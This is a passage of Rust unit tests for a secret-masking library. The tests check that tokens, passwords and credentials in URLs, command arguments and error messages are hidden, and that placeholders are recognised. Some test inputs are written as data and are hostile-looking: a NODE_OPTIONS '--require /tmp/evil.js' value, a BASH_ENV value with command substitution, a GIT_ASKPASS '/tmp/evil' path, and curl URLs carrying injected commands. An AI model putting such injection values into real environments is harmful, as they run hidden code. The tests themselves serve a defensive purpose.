        let pieces = ["TOKEN=", "\"token\":", "--token ", "/s/abc123x", "'", "\"", "\\", ";", " ", "$(", "`", "abc1", "[", "]", "{", "}", "|", "&", "\n", "x://", "u:p", "@h", "?token=", "Authorization: Bearer ", "%41", "/"];
        // a fixed walk through the combinations, the same on every machine
        let mut n: u64 = 7;
        for _ in 0..40_000 {
            let mut given = String::new();
            for _ in 0..9 {
                n = n.wrapping_mul(6_364_136_223_846_793_005).wrapping_add(1_442_695_040_888_963_407);
                given.push_str(pieces[(n >> 33) as usize % pieces.len()]);
            }
            for code in [SH, CMD, POWERSHELL, LANGUAGE] {
                let shown = mask_code(&given, code);
                // the shown parts stand in the text in order, with only inert signs between them
                let mut parts = shown.split(MASK);
                let mut rest = given.strip_prefix(parts.next().unwrap()).unwrap();
                for part in parts {
                    let len = (1..=rest.len()).find(|&i| rest.is_char_boundary(i) && rest[i..].starts_with(part) && (!part.is_empty() || i == rest.len())).unwrap_or_else(|| panic!("{given:?} -> {shown:?}"));
                    assert_eq!(inert_run(&rest[..len], code.percent), len, "{given:?} -> {shown:?}");
                    rest = &rest[len + part.len()..];
                }
            }
        }
    }

    #[test]
    fn single_words_in_code_are_still_hidden() {
        let m = MASK;
        for (command, given, shown) in [
            ("sh", "export API_KEY=\"s1\"; node x --token s2", format!("export API_KEY=\"{m}\"; node x --token {m}")),
            ("sh", "curl -H \"X-Api-Key: s1\" https://u:s2@h/?token=s3&x=1", format!("curl -H \"X-Api-Key: {m}\" https://{m}@h/?token={m}&x=1")),
            ("sh", "x --config '{\"token\":\"s1\"}'", format!("x --config '{{\"token\":\"{m}\"}}'")),
            ("sh", "x --config \"{\\\"token\\\":\\\"s1\\\"}\"", format!("x --config \"{{\\\"token\\\":\\\"{m}\\\"}}\"")),
            ("python", "h={'Authorization': 'Bearer s1'}; token = \"s2\"", format!("h={{'Authorization': 'Bearer {m}'}}; token = \"{m}\"")),
            ("python", "get('https://h/?api_key=s1')", format!("get('https://h/?api_key={m}')")),
        ] {
            assert_eq!(mask_args(command, &args(&["-c", given]))[1], shown);
        }
        let given = ["run", "-e", "API_KEY=a $b", "node", "-e", "code()", "--token", "s1"];
        assert_eq!(mask_args("docker", &args(&given)), args(&["run", "-e", &format!("API_KEY={m}"), "node", "-e", "code()", "--token", m]));
    }

    #[test]
    fn more_forms_of_secrets_are_hidden_in_plain_arguments() {
        let m = MASK;
        for (given, shown) in [
            (vec!["--user", "admin:s1"], vec!["--user".into(), format!("admin:{m}")]),
            (vec!["-u", "admin:s1"], vec!["-u".into(), format!("admin:{m}")]),
            (vec!["password:s1", "/password:s1"], vec![format!("password:{m}"), format!("/password:{m}")]),
            (vec!["/p:Password=s1", "--arg:token=s1"], vec![format!("/p:Password={m}"), format!("--arg:token={m}")]),
            (vec!["--parola", "s1", "--sifre=s1", "ŞİFRE=s1"], vec!["--parola".into(), m.into(), format!("--sifre={m}"), format!("ŞİFRE={m}")]),
            (vec!["Server=h;User ID=a;Pwd=s$1"], vec!["Server=h;User ID=a;Pwd=s$1".replace("s$1", m)]),
            (vec!["AccountName=a;AccountKey=s1==;Suffix=x"], vec![format!("AccountName=a;AccountKey={m};Suffix=x")]),
            (vec!["host=h password=s1 dbname=d"], vec![format!("host=h password={m} dbname=d")]),
            (vec!["jdbc:sqlserver://h;user=a;password=s1"], vec![format!("jdbc:sqlserver://h;user=a;password={m}")]),
            (vec!["u:s1@tcp(h:3306)/db", "//u:s1@h/"], vec![format!("{m}@tcp(h:3306)/db"), format!("//{m}@h/")]),
            (vec!["{\"tokens\":[\"s1\"],\"url\":\"https://u:s1@h/\"}"], vec![format!("{{\"tokens\":[\"{m}\"],\"url\":\"https://{m}@h/\"}}")]),
        ] {
            assert_eq!(mask_args("x", &args(&given)), shown);
            assert_eq!(mask_args("x", &shown), shown, "masking twice changes nothing");
        }
        for (command, plain) in [
            ("docker", vec!["run", "-u", "node:node", "--user", "app:app", "-v", "/keys:/keys"]),
            ("python", vec!["-u", "server:app"]),
            ("x", vec!["-u", "1000:1000", "npm:pkg@1.0", "git@github.com:a/b", "A=1;B=2"]),
        ] {
            assert_eq!(mask_args(command, &args(&plain)), args(&plain));
        }
        // a very long or deep argument is no problem
        mask_args("x", &["a=".repeat(200_000), "--token a ".repeat(20_000), "[".repeat(100_000)]);
    }

    #[test]
    fn a_login_of_a_program_run_by_an_interpreter_is_hidden() {
        let m = MASK;
        for command in ["node", "python3", "x"] {
            assert_eq!(mask_args(command, &args(&["server.js", "--user", "a:s1"])), args(&["server.js", "--user", &format!("a:{m}")]), "{command}");
        }
        for (command, plain) in [("python", ["-u", "server:app"]), ("bash", ["--login", "a:b"]), ("docker", ["--user", "app:app"])] {
            assert_eq!(mask_args(command, &args(&plain)), args(&plain));
        }
    }

    #[test]
    fn a_letter_written_with_a_separate_mark_is_the_same_letter() {
        let m = MASK;
        for name in ["s\u{327}ifre", "S\u{327}I\u{307}FRE"] {
            assert_eq!(mask_args("x", &args(&[&format!("{name}=s1")])), args(&[&format!("{name}={m}")]));
            assert_eq!(mask_text(&format!("{name}=s1")), format!("{name}={m}"));
        }
    }

    #[test]
    fn a_placeholder_is_found_where_a_secret_stands() {
        for (given, found) in [
            (vec!["--token", "***"], true),
            (vec!["--token=[redacted]"], true),
            (vec!["-e", "API_KEY=<redacted>"], true),
            (vec!["--header", "Authorization: Bearer ***"], true),
            (vec!["https://h.invalid/?a=1&token=***"], true),
            (vec!["https://u:***@h.invalid/"], true),
            (vec!["--token", "@keychain"], true),
            (vec!["--glob", "***", "***"], false),
            (vec!["--token", "--verbose", "***"], false),
            (vec!["--mode=***", "https://h.invalid/***?q=***"], false),
        ] {
            assert_eq!(args_have_placeholder(&args(&given)), found, "{given:?}");
        }
        assert!(is_placeholder("@keychain") && !is_placeholder("me@keychain"));
        for v in ["@KEYCHAIN", " @keychain", "@keychain\n", " *** ", "* * *", "\u{FF0A}\u{FF0A}\u{FF0A}", "\u{25CF}\u{25CF}\u{25CF}\u{25CF}", "\u{2022} \u{2022} \u{2022}", "Bearer \u{25CF}\u{25CF}\u{25CF}", "<hidden>", "<HIDDEN>", "[Hidden]", " [REDACTED] "] {
            assert!(is_placeholder(v), "{v:?}");
        }
        for v in [
            "\"***\"", "'***'", "`***`", "\"[redacted]\"", "' * * * '", "Bearer * * *", "bearer * * * * *", "Bearer \"***\"", "\"Bearer ***\"", "Token [masked]", "***REDACTED***", "***redacted***", "***Hidden***",
            "Bearer ***REDACTED***", "[masked]", "<MASKED>", "<secret>", "[gizli]", "<gizli>", "[G\u{130}ZL\u{130}]", "\u{2588}\u{2588}\u{2588}\u{2588}\u{2588}", "\u{2593}\u{2593}\u{2593}", "sk-***", "sk-proj-*****", "ghp_***",
            "Bearer sk-***", "sk-\u{2022}\u{2022}\u{2022}\u{2022}", "__openclaw_redacted__", "Bearer __OpenClaw_Redacted__",
        ] {
            assert!(is_placeholder(v), "{v:?}");
        }
        for v in [
            "sk-ant-api03-***", "Bearer sk-ant-api03-***", "\"sk-ant-api03-****\"", "sk-service-account-***", "key_2024_production_***", "[SECRET]", "[ redacted ]", "< hidden >", "Bearer [ Masked ]", "( gizli )", "(***)", "[***]",
            "< * * * >", "****-****", "****-****-****-****", "Bearer ****_****", "Token token=***", "Token token=\"***\", id=\"a\"", "token api_key=[ hidden ]",
        ] {
            assert!(is_placeholder(v), "{v:?}");
        }
        assert!(args_have_placeholder(&args(&["--token", "sk-ant-api03-***"])) && args_have_placeholder(&args(&["--header", "Authorization: Token token=***"])) && address_has_placeholder("https://h.invalid/?token=sk-ant-api03-***"));
        for v in [
            "[]", "<>", "( )", "(**)", "[a]", "[secret", "secret]", "f(***)", "log[redacted]", "[not hidden]", "(secret|hidden)", "**-**", "***-", "-***", "***-abc", "a-much-too-long-start-of-a-key-1-***", "Token token=abc",
            "Token user=***", "Token",
        ] {
            assert!(!is_placeholder(v), "{v:?}");
        }
        for v in [
            "user:***", "***:***", "user:[redacted]", "[REDACTED].", "***.", "***,", "\"***\",", "{***}", "$***", "${***}", "sk-ant-api03-\u{2026}", "sk-ant-api03-...", "sk-...", "ghp_...", "Bearer sk-ant-api03-\u{2026}",
            "Bearer ***.", "Basic user:***",
        ] {
            assert!(is_placeholder(v), "{v:?}");
        }
        for v in ["https://h.invalid/?token=Bearer%20*%20*%20*", "https://h.invalid/?token=Bearer+***", "https://h.invalid/?token=%2A%2A%2A", "https://u:%2A%2A%2A@h.invalid/"] {
            assert!(address_has_placeholder(v), "{v}");
        }
        assert!(!address_has_placeholder("https://h.invalid/?token=a%2Ab%20c&glob=%2A%2A%2A"));
        assert!(args_have_placeholder(&args(&["-u", "user:***"])) && !args_have_placeholder(&args(&["-u", "user:pw", "a:***"])));
        // real letters behind the start of a key, names of variables, patterns
        for v in [
            "sk-ant-api03-abcd", "sk-ant-api03-abcd...", "sk-ant-api03-..abcd", "sk-ant-api03-", "sk-ant-api03", "folder-name-...", "user:pw", "user:**", "/a/b:***", "${TOKEN}", "{TOKEN}", "{secret}", "$TOKEN", "{**}", "$", "{}", "...",
            ".", "**.", "* * * * *.", "see...",
        ] {
            assert!(!is_placeholder(v), "{v:?}");
        }
        assert!(has_mask("https://h.invalid/?token=__openclaw_redacted__"));
        for v in [
            "xxxx", "XXXX", "", " ", "**", "*", "* * * * *", "0 0 * * *", "src/**", "hidden", "a***", "...", "redacted", "masked", "secret", "gizli", "\"", "\"\"", "'**'", "\"...\"", "Bearer", "Bearer ...", "Bearer **",
            "Bearer abc", "*secret*", "**/secret/**", "sk-**", "sk-", "--***", "a-long-folder-name-***", "sk-***abc", "***abc", "\u{2588}\u{2588}",
        ] {
            assert!(!is_placeholder(v), "{v:?}");
        }
    }

    #[test]
    fn a_variable_that_can_run_shows_what_it_runs() {
        let m = MASK;
        for (name, value, shown) in [
            ("GH_PASS", "a b", m.to_string()),
            ("ŞİFRE", "x", m.into()),
            ("DB", "postgres://u:s$1@h/db", m.into()),
            ("DB", "Server=h;Uid=a;Pwd=s1", m.into()),
            ("DB", "host=h password=s1 dbname=d", format!("host=h password={m} dbname=d")),
            ("MODE", "fast", "fast".into()),
            ("NODE_OPTIONS", "--require /tmp/evil.js --title token=s1", format!("--require /tmp/evil.js --title token={m}")),
            ("BASH_ENV", "$(TOKEN='a\\';evil;'')", "$(TOKEN='a\\';evil;'')".into()),
            ("GIT_ASKPASS", "/tmp/evil", "/tmp/evil".into()),
            ("PASSWORD_COMMAND", "evil", "evil".into()),
        ] {
            assert_eq!(mask_setting(name, value), shown, "{name}");
        }
        for n in ["SLACK_WEBHOOK", "webHook", "WEBHOOKS", "--webhook-token", "ANAHTAR", "API_ANAHTARI", "PIN"] {
            assert!(is_secret_name(n), "{n}");
        }
    }

    #[test]
    fn passwords_with_odd_signs_and_nested_addresses_are_hidden() {
        let m = MASK;
        for (raw, shown) in [
            ("https://u:hun$hunter2@h/x", format!("https://{m}@h/x")),
            ("https://u:a(b){c d@h/x", format!("https://{m}@h/x")),
            ("https://u:a;b|c@h/", format!("https://{m}@h/")),
            ("postgres://u:p#w?x/y@h:5/db", format!("postgres://{m}@h:5/db")),
            ("https://h/?token=ab$cd(e)&x=1", format!("https://h/?token={m}&x=1")),
            ("https://h/?token=a?b;c", format!("https://h/?token={m}")),
            ("https://h/a;token=zz/b;v=1?c=2", format!("https://h/a;token={m}/b;v=1?c=2")),
            ("https://h/?a=1;token=zz", format!("https://h/?a=1;token={m}")),
            ("https://h/?next=https://u:pw@g/?token=zz&y=1", format!("https://h/?next=https://{m}@g/?token={m}&y=1")),
            ("https://h/https://u:pw@g/", format!("https://h/https://{m}@g/")),
            ("https://h/?next=https%3A%2F%2Fu%3Apw%40g%2F&y=1", format!("https://h/?next={m}&y=1")),
            ("https://h/?next=https%253A%252F%252Fg%252F%253Ftoken%253Dzz", format!("https://h/?next={m}")),
            ("https://h/?next=https%3A%2F%2Fg%2Fdocs", "https://h/?next=https%3A%2F%2Fg%2Fdocs".into()),
            ("kafka://a:pw@h1:1,kafka://b:pw@h2:2", format!("kafka://{m}@h1:1,kafka://{m}@h2:2")),
            ("jdbc:postgresql://u:pw@h/db", format!("jdbc:postgresql://{m}@h/db")),
        ] {
            assert_eq!(mask_url(raw), shown);
            assert_eq!(mask_url(&shown), shown, "masking twice changes nothing");
            assert_eq!(mask_args("npx", &args(&[raw])), args(&[&shown]), "as an argument");
        }
        assert_eq!(mask_urls_in("refused: https://u:hun$h(x@h/?token=t$x, sorry"), format!("refused: https://{m}@h/?token={m} sorry"));
    }

    /// S2-213
    #[test]
    fn a_key_in_the_path_of_an_address_is_hidden() {
        let m = MASK;
        let (hex, mixed, uuid) = ("0a1b2c3d".repeat(4), "aB3dE5fG7hJ9kL1mN3pQ", "01234567-89ab-4cde-8f01-23456789abcd");
        for (raw, shown) in [
            (format!("https://h.invalid/s/{hex}/sse"), format!("https://h.invalid/s/{m}/sse")),
            (format!("https://h.invalid/mcp/{uuid}"), format!("https://h.invalid/mcp/{m}")),
            (format!("https://h.invalid/api/{mixed}/mcp?x=1"), format!("https://h.invalid/api/{m}/mcp?x=1")),
            (format!("https://h.invalid/a-{mixed}_b-c/mcp/"), format!("https://h.invalid/{m}/mcp/")),
            ("https://h.invalid/mcp/qWeRtYuIoPaSdFgH".into(), format!("https://h.invalid/mcp/{m}")),
            ("https://h.invalid/s/abc123/sse".into(), format!("https://h.invalid/s/{m}/sse")),
            ("https://h.invalid/token/abc123".into(), format!("https://h.invalid/token/{m}")),
            (format!("https://h.invalid/a;v=1/{hex}/b"), format!("https://h.invalid/a;v=1/{m}/b")),
            (format!("https://h.invalid/s/{hex}/https://g.invalid/s/{hex}"), format!("https://h.invalid/s/{m}/https://g.invalid/s/{m}")),
            (format!("https://h.invalid/?next=https://g.invalid/s/{hex}/x"), format!("https://h.invalid/?next=https://g.invalid/s/{m}/x")),
        ] {
            assert_eq!(mask_url(&raw), shown);
            assert_eq!(mask_url(&shown), shown, "masking twice changes nothing");
            assert!(has_mask(&shown));
            assert_eq!(mask_args("npx", &args(&["mcp-remote", &raw])), args(&["mcp-remote", &shown]), "as an argument");
            assert_eq!(mask_text(&format!("error for url ({raw}): refused")), format!("error for url ({shown}): refused"));
            let line = format!("npx mcp-remote {raw} --x");
            if !raw.contains([';', '?']) && raw.matches("://").count() == 1 {
                assert_eq!(mask_command(&line), format!("npx mcp-remote {shown} --x"));
            }
            assert_eq!(keep_args("npx", &args(&["mcp-remote", &shown]), &args(&["mcp-remote", &raw])), Some(args(&["mcp-remote", &raw])));
        }
        let pinned = format!("git+https://h.invalid/me/tool@{}", "0a1b2c3d".repeat(5));
        for plain in [
            "https://h.invalid/client/v4/accounts/me/ai/v1",
            "https://github.com/wonderwhy-er/DesktopCommanderMCP",
            "https://github.com/awslabs/mcp/tree/main/src/aws-documentation-mcp-server",
            "https://h.invalid/api/2024-11-05/openai/gpt-oss-120b",
            "https://h.invalid/oauth/authorize",
            "https://h.invalid/token/v1",
            &pinned,
        ] {
            assert_eq!(mask_url(plain), plain);
            assert_eq!(mask_args("npx", &args(&[plain])), args(&[plain]));
            assert_eq!(mask_command(&format!("x {plain}")), format!("x {plain}"));
        }
        // what runs is shown: an address that is the program, and signs with a meaning in code
        for code in [format!("https://h/{hex}/x --y"), format!("curl https://h/$(evil{hex})/x"), format!("curl https://h/{hex}`evil`/x")] {
            assert_eq!(mask_command(&code), code);
        }
    }

    #[test]
    fn messages_hide_what_they_quote() {
        let m = MASK;
        for (raw, shown) in [
            ("bad API_KEY=X9, stop", format!("bad API_KEY={m}, stop")),
            ("got {\"token\":\"X9\",\"a\":1}", format!("got {{\"token\":\"{m}\",\"a\":1}}")),
            ("sent \"{\\\"token\\\":\\\"X9\\\"}\"", format!("sent \"{{\\\"token\\\":\\\"{m}\\\"}}\"")),
            ("Authorization: Bearer X9\nnext", format!("Authorization: {m}\nnext")),
            ("with Bearer abc123def now", format!("with Bearer {m} now")),
            ("unexpected token: expected ident", "unexpected token: expected ident".into()),
            ("bearer token missing, --token is required", "bearer token missing, --token is required".into()),
            ("ağ hatası İ", "ağ hatası İ".into()),
        ] {
            assert_eq!(mask_text(raw), shown);
        }
    }

    #[test]
    fn a_mask_sent_back_keeps_the_stored_argument_or_is_refused() {
        let old = args(&["--api-key", "K1", "--token", "K2", "https://a:P1@h/", "https://b:P2@h/", "--n", "1"]);
        let shown = mask_args("server", &old);
        assert_eq!(keep_args("server", &shown, &old), Some(old.clone()));
        // another argument changed, or the options in another order
        let mut other = shown.clone();
        other[7] = "2".into();
        let mut want = old.clone();
        want[7] = "2".into();
        assert_eq!(keep_args("server", &other, &old), Some(want));
        assert_eq!(keep_args("server", &args(&["--token", MASK, "--api-key", MASK]), &old), Some(args(&["--token", "K2", "--api-key", "K1"])));
        // one of two that look the same: nobody can tell which
        assert_eq!(keep_args("server", &shown[5..6], &old), None);
        // ... unless they are the same
        let twins = args(&["https://a:P1@h/", "https://a:P1@h/"]);
        assert_eq!(keep_args("server", &shown[5..6], &twins), Some(args(&["https://a:P1@h/"])));
        // the mask under another option, changed around, cut, or on its own
        for bad in [vec!["--password", MASK], vec!["https://\u{2022}\u{2022}\u{2022}\u{2022}\u{2022}\u{2022}@evil/"], vec!["--api-key", "\u{2022}\u{2022}\u{2022}\u{2022}\u{2022}"], vec![MASK]] {
            assert_eq!(keep_args("server", &args(&bad), &old), None, "{bad:?}");
        }
    }
}
